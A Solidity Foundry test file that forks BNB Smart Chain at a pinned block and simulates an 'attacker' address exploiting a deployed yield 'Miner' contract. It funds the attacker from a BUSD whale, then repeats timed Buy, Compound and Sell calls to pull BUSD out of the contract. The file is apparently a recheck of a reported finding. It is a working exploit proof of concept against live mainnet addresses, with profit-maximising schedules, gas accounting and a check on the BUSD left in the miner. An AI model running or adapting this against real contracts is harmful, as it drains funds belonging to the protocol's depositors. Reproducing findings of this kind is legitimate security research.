// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;
interface Vm {
    function createSelectFork(string calldata, uint256) external returns(uint256);
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function warp(uint256) external;
    function envOr(string calldata, uint256) external returns(uint256);
    function envString(string calldata) external returns(string memory);
}

interface IMiner {
    function Buy(address ref,uint256 amount) external;
    function Compound(bool isCompound) external;
    function Sell() external;
}
interface IERC20 { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); }
contract BlitzRecheck {
    Vm constant vm=Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant BLITZ=0xF376807DcdbAa0d7FA86E7c9EAcC58d11ad710E4;
    address constant MINER=0xa03a23450662Bdb4A37fCe0d5910a17EB9512e12;
    address constant TIMER=0x27b68Da124A01b1d633e7F5DA196e12Fc0644BCa;
    address constant BUSD=0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
    address constant BUSD_WHALE=0xF977814e90dA44bFA03b6295A0616a897441aceC;
    address attacker=address(0xA77AC);
    uint256 PIN;
    event log_named_uint(string key,uint256 val);
    function setUp() public {
        PIN=vm.envOr("PIN",uint256(142306078));
        vm.createSelectFork(vm.envString("BSC_RPC"),PIN);
    }
    function test_fork_and_state() public {
        require(block.number==PIN,"pin");
        (bool ok,bytes memory ret)=MINER.staticcall(abi.encodeWithSignature("COMPOUND_FOR_NO_TAX_WITHDRAWAL()"));
        require(ok,"getter"); uint256 v=abi.decode(ret,(uint256));
        emit log_named_uint("COMPOUND_FOR_NO_TAX_WITHDRAWAL",v);
        require(v==2,"live threshold 2");
        require(IERC20(BUSD).balanceOf(MINER)==28840898637807191730,"miner busd");
        require(IERC20(BUSD).balanceOf(TIMER)==17334261345030489875,"timer busd");
        require(attacker.code.length==0,"attacker eoa");
    }
    function _fund(uint256 X) internal { vm.prank(BUSD_WHALE); IERC20(BUSD).transfer(attacker,X); }
    function _buy(uint256 X) internal {
        vm.startPrank(attacker);
        IERC20(BUSD).approve(MINER,type(uint256).max);
        (bool s,)=MINER.call(abi.encodeWithSignature("Buy(address,uint256)",attacker,X));
        require(s,"buy");
        vm.stopPrank();
    }
    function _comp() internal { vm.prank(attacker); (bool s,)=MINER.call(abi.encodeWithSignature("Compound(bool)",true)); require(s,"compound"); }
    function _sell() internal { vm.prank(attacker); (bool s,)=MINER.call(abi.encodeWithSignature("Sell()")); require(s,"sell"); }
    function _bal() internal view returns(uint256){ return IERC20(BUSD).balanceOf(attacker); }
    function test_earliest_strategy_24d() public {
        uint256 X=5e18; _fund(X);
        uint256 g0=gasleft();
        _buy(X); uint256 gBuy=g0-gasleft();
        uint256 t=block.timestamp;
        // ni=10 compounds 12h apart
        uint256 gC=0;
        for(uint256 i=0;i<10;i++){ vm.warp(t+12*3600*(i+1)); uint256 g=gasleft(); _comp(); gC+=g-gasleft(); }
        uint256 tAfter=t+120*3600;
        vm.warp(tAfter+24*3600); uint256 gS0=gasleft(); _sell(); uint256 gSell=gS0-gasleft();
        emit log_named_uint("first_sell_attacker_bal",_bal());
        // continue cycles until 24 days
        uint256 cur=tAfter+24*3600;
        uint256 n=1;
        while(true){
            uint256 nextSell=cur+48*3600;
            if(nextSell>t+24*86400) break;
            vm.warp(cur+12*3600); g0=gasleft(); _comp(); gC+=g0-gasleft();
            vm.warp(cur+24*3600); g0=gasleft(); _comp(); gC+=g0-gasleft();
            vm.warp(nextSell); g0=gasleft(); _sell(); gSell+=g0-gasleft();
            cur=nextSell; n++;
            if(n%4==0) { emit log_named_uint("sell_index",n); emit log_named_uint("attacker_bal_milestone",_bal()); }
        }
        uint256 profit=_bal()-X;
        emit log_named_uint("final_profit_raw",profit);
        emit log_named_uint("sells",n);
        emit log_named_uint("gas_buy",gBuy);
        emit log_named_uint("gas_compound_total",gC);
        emit log_named_uint("gas_sell_total",gSell);
        emit log_named_uint("miner_bal_left",IERC20(BUSD).balanceOf(MINER));
        emit log_named_uint("attacker_bal",_bal());
    }
    function test_dossier_60day_reproduce() public {
        uint256 X=5e18; _fund(X); _buy(X);
        uint256 t=block.timestamp;
        for(uint256 i=0;i<30;i++){ vm.warp(t+(i+1)*86400); _comp(); }
        for(uint256 i=0;i<30;i++){ vm.warp(t+(30+i+1)*86400); _sell(); }
        emit log_named_uint("dossier_final_attacker",_bal());
        emit log_named_uint("dossier_profit",_bal()-X);
        require(_bal()==25130936404310119954,"matches dossier");
    }
    function test_negative_one_day_roundtrip() public {
        uint256 X=5e18; _fund(X); _buy(X);
        vm.warp(block.timestamp+86400); _sell();
        emit log_named_uint("one_day_final",_bal());
        require(_bal()<X,"loss");
    }

    function _runClean(uint256 ni, uint256 horizonDays) internal {
        uint256 X=5e18; _fund(X);
        vm.startPrank(attacker);
        uint256 g=gasleft(); IERC20(BUSD).approve(MINER,type(uint256).max); uint256 gApprove=g-gasleft();
        g=gasleft(); IMiner(MINER).Buy(attacker,X); uint256 gBuy=g-gasleft();
        uint256 t=block.timestamp;
        uint256 gC=0; uint256 nC=0; uint256 gS=0; uint256 nS=0;
        for(uint256 i=0;i<ni;i++){ vm.warp(t+12*3600*(i+1)); g=gasleft(); IMiner(MINER).Compound(true); gC+=g-gasleft(); nC++; }
        uint256 cur=t+ni*12*3600+24*3600;
        vm.warp(cur); g=gasleft(); IMiner(MINER).Sell(); gS+=g-gasleft(); nS++;
        while(cur+48*3600 <= t+horizonDays*86400){
            vm.warp(cur+12*3600); g=gasleft(); IMiner(MINER).Compound(true); gC+=g-gasleft(); nC++;
            vm.warp(cur+24*3600); g=gasleft(); IMiner(MINER).Compound(true); gC+=g-gasleft(); nC++;
            cur=cur+48*3600;
            vm.warp(cur); g=gasleft(); IMiner(MINER).Sell(); gS+=g-gasleft(); nS++;
        }
        vm.stopPrank();
        uint256 bal=_bal();
        uint256 txs=2+nC+nS;
        uint256 totalGas=gApprove+gBuy+gC+gS+txs*21000;
        emit log_named_uint("ni",ni);
        emit log_named_uint("final_attacker_bal",bal);
        emit log_named_uint("gross_profit",bal-X);
        emit log_named_uint("n_compound",nC);
        emit log_named_uint("n_sell",nS);
        emit log_named_uint("g_approve",gApprove);
        emit log_named_uint("g_buy",gBuy);
        emit log_named_uint("g_compound_total",gC);
        emit log_named_uint("g_sell_total",gS);
        emit log_named_uint("total_gas_incl_intrinsic",totalGas);
        emit log_named_uint("miner_busd_left",IERC20(BUSD).balanceOf(MINER));
    }
    function test_ni11_day24_5_clean() public { _runClean(11,24); } // ends at 24.5d due cycle; horizon 24 excludes? check
    function test_ni11_exact() public {
        // ni=11, sells at 6.5d + every 2d through 24.5d (10 sells)
        uint256 X=5e18; _fund(X); vm.startPrank(attacker);
        uint256 g=gasleft(); IERC20(BUSD).approve(MINER,type(uint256).max); uint256 gA=g-gasleft();
        g=gasleft(); IMiner(MINER).Buy(attacker,X); uint256 gB=g-gasleft();
        uint256 t=block.timestamp; uint256 gC=0; uint256 gS=0; uint256 nC=0; uint256 nS=0;
        for(uint256 i=0;i<11;i++){ vm.warp(t+12*3600*(i+1)); g=gasleft(); IMiner(MINER).Compound(true); gC+=g-gasleft(); nC++; }
        uint256 cur=t+11*12*3600+24*3600;
        for(uint256 k=0;k<10;k++){
            if(k>0){
                vm.warp(cur+12*3600); g=gasleft(); IMiner(MINER).Compound(true); gC+=g-gasleft(); nC++;
                vm.warp(cur+24*3600); g=gasleft(); IMiner(MINER).Compound(true); gC+=g-gasleft(); nC++;
                cur=cur+48*3600;
            }
            vm.warp(cur); g=gasleft(); IMiner(MINER).Sell(); gS+=g-gasleft(); nS++;
        }
        vm.stopPrank();
        uint256 bal=_bal(); uint256 txs=2+nC+nS;
        emit log_named_uint("ni11_final_bal",bal);
        emit log_named_uint("ni11_profit",bal-X);
        emit log_named_uint("ni11_sells",nS);
        emit log_named_uint("ni11_compounds",nC);
        emit log_named_uint("ni11_gas_total",gA+gB+gC+gS+txs*21000);
        emit log_named_uint("ni11_g_approve",gA);
        emit log_named_uint("ni11_g_buy",gB);
        emit log_named_uint("ni11_time_days_x100",(block.timestamp-t)*100/86400);
    }
    function test_ni12_exact() public {
        // ni=12, sells at 7d + every 2d through 25d (10 sells)
        uint256 X=5e18; _fund(X); vm.startPrank(attacker);
        uint256 g=gasleft(); IERC20(BUSD).approve(MINER,type(uint256).max); uint256 gA=g-gasleft();
        g=gasleft(); IMiner(MINER).Buy(attacker,X); uint256 gB=g-gasleft();
        uint256 t=block.timestamp; uint256 gC=0; uint256 gS=0; uint256 nC=0; uint256 nS=0;
        for(uint256 i=0;i<12;i++){ vm.warp(t+12*3600*(i+1)); g=gasleft(); IMiner(MINER).Compound(true); gC+=g-gasleft(); nC++; }
        uint256 cur=t+12*12*3600+24*3600;
        for(uint256 k=0;k<10;k++){
            if(k>0){
                vm.warp(cur+12*3600); g=gasleft(); IMiner(MINER).Compound(true); gC+=g-gasleft(); nC++;
                vm.warp(cur+24*3600); g=gasleft(); IMiner(MINER).Compound(true); gC+=g-gasleft(); nC++;
                cur=cur+48*3600;
            }
            vm.warp(cur); g=gasleft(); IMiner(MINER).Sell(); gS+=g-gasleft(); nS++;
        }
        vm.stopPrank();
        uint256 bal=_bal(); uint256 txs=2+nC+nS;
        emit log_named_uint("ni12_final_bal",bal);
        emit log_named_uint("ni12_profit",bal-X);
        emit log_named_uint("ni12_sells",nS);
        emit log_named_uint("ni12_compounds",nC);
        emit log_named_uint("ni12_gas_total",gA+gB+gC+gS+txs*21000);
        emit log_named_uint("ni12_g_approve",gA);
        emit log_named_uint("ni12_g_buy",gB);
        emit log_named_uint("ni12_time_days_x100",(block.timestamp-t)*100/86400);
    }

}
